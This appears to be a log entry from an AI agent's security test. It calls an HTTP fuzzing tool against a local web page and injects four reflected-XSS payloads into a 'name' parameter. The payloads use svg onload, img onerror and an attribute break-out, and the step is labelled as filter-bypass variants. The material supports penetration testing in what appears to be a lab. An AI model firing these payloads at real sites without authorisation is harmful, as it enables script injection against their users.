# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":2048,"query":{"name":"{{params(p)}}"},"timeout":10,"url":"http://127.0.0.1:32958/page","variables":{"p":["\"\u003e\u003csvg onload=alert(/XSS/)\u003e","\" autofocus onfocus=alert(/XSS/) x=\"","\"\u003e\u003cimg src=x onerror=alert(/XSS/)\u003e","\"\u003e\u003csvg/onload=alert(/XSS/)\u003e"]}},"identifier":"bypass_payload_variants"}
```

